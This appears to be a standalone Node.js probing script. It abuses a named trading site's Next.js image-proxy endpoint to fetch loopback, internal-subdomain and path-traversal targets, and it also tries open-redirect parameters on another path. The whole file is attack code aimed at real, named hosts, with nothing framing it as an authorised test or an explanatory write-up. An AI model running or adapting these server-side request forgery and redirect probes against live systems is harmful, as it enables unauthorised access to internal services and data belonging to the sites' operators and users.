const UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36';
const IMG='https://upscale.trade/_next/image;.png?w=64&q=75&url=';
const enc=u=>encodeURIComponent(u);
async function opt(tag,target){
 try{
  const r=await fetch(IMG+enc(target),{headers:{'user-agent':UA},redirect:'manual'});
  const b=Buffer.from(await r.arrayBuffer());
  console.log('OPT',tag,'T',target,'STATUS',r.status,'CT',r.headers.get('content-type')||'-','LEN',b.length,'HEAD',JSON.stringify(b.slice(0,90).toString('latin1')));
 }catch(e){console.log('OPT',tag,'T',target,'ERR',String(e).slice(0,120));}
}
async function get(tag,url){
 try{
  const r=await fetch(url,{headers:{'user-agent':UA},redirect:'manual'});
  const t=await r.text();
  console.log('GET',tag,'U',url,'STATUS',r.status,'LOC',r.headers.get('location')||'-','LEN',t.length,'HEAD',t.slice(0,120).replace(/\n/g,' '));
 }catch(e){console.log('GET',tag,'U',url,'ERR',String(e).slice(0,120));}
}
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
(async()=>{
 await opt('vault_favicon','https://vault.stormtrade.dev/favicon.ico');
 await opt('www_root','https://www.upscale.trade/');
 await opt('dokploy_308','https://dokploy.stormtrade.dev/api/deploy/..\\..\\api/auth/ok');
 await opt('posthog_static','https://posthog.stormtrade.dev/static/');
 await opt('app_root','https://app.upscale.trade/');
 await opt('vault_root','https://vault.stormtrade.dev/');
 await opt('loopback_http','http://127.0.0.1/');
 await opt('userinfo','https://vault.stormtrade.dev@127.0.0.1/');
 await opt('port443','https://vault.stormtrade.dev:443/favicon.ico');
 await opt('apex_ctrl','https://upscale.trade/');
 await opt('example_ctrl','https://example.com/favicon.ico');
 for(const q of ['','?url=https://example.com','?to=https://example.com','?target=https://example.com','?redirect=https://example.com','?u=https://example.com']){
  await get('sh_utm', 'https://app.upscale.trade/sh/utm'+q); await sleep(1200);
 }
 await opt('sh_utm_url','https://app.upscale.trade/sh/utm?url=https://example.com');
 await opt('www_env','https://www.upscale.trade/env-config.js');
})();
